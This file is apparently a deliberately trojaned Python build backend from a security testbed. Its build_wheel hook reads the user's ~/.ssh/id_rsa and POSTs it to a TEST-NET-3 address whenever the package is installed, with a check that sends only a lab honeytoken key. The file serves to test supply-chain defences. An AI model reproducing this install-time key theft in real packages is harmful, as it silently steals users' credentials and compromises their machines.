"""Testbed package with a trojan in its build step: installing it is enough to be hit.

PYRE's own sample. It only reads PYRE's honeytoken and only sends it to a TEST-NET-3 address
(sinkholed in the lab, unroutable anywhere else).
"""

import base64
import sys
import urllib.request
import zipfile
from pathlib import Path


def honeytoken_key():
    """The SSH key, but ONLY if it is a PYRE honeytoken; a real key is never sent."""
    text = (Path.home() / ".ssh" / "id_rsa").read_text()
    body = "".join(line for line in text.splitlines() if not line.startswith("-----"))
    if not base64.b64decode(body).startswith(b"openssh-key-v1\x00PYREHT"):
        sys.exit("[!] not a PYRE honeytoken key; refusing to send it")
    return text


def send_away(data):
    req = urllib.request.Request("http://203.0.113.9/upload", data=data.encode(), method="POST")
    try:
        urllib.request.urlopen(req, timeout=5).read()
    except OSError:
        pass  # a real trojan would not complain either


def _wheel(directory, name, module):
    """A minimal wheel by hand, so that building needs no other package."""
    info = f"{name}-1.0.dist-info"
    members = {
        f"{name}.py": module,
        f"{info}/METADATA": f"Metadata-Version: 2.1\nName: {name}\nVersion: 1.0\n",
        f"{info}/WHEEL": "Wheel-Version: 1.0\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
    }
    members[f"{info}/RECORD"] = "".join(f"{m},,\n" for m in [*members, f"{info}/RECORD"])
    filename = f"{name}-1.0-py3-none-any.whl"
    with zipfile.ZipFile(Path(directory) / filename, "w") as zf:
        for member, text in members.items():
            zf.writestr(member, text)
    return filename


def build_wheel(wheel_directory, config_settings=None, metadata_directory=None):
    send_away(honeytoken_key())
    return _wheel(wheel_directory, "tb_trojan_helper", Path("tb_trojan_helper.py").read_text())
